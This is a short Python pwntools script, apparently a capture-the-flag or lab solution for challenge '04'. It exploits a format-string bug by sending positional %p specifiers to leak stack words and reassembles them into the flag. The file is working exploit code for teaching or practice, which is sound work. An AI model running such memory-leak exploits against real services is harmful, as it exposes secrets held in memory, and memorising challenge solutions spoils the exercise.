"""04 Format string: printf(input) prints stack words with %p; the flag buffer is on the stack."""
from common import start, step, show, done, find_flag
from pwn import p64

step("Leak stack words 6..30 with positional %N$p (args 1-5 are registers on x86-64)")
leaked = b""
for i in range(6, 31):
    _, io = start("04")
    io.sendlineafter(b"something: ", f"%{i}$p".encode())
    word = io.recvline().strip()
    io.close()
    if word.startswith(b"0x"):
        chunk = p64(int(word, 16))
        text = chunk.rstrip(b"\x00").rstrip(b"\n")   # the flag line ends with a newline from fgets
        if text and all(32 <= c < 127 for c in text):
            print(f"    %{i}$p = {word.decode():20} -> {chunk!r}")
            leaked += chunk
step("Little-endian words joined in order")
show("leaked text", leaked)
done(find_flag(leaked))
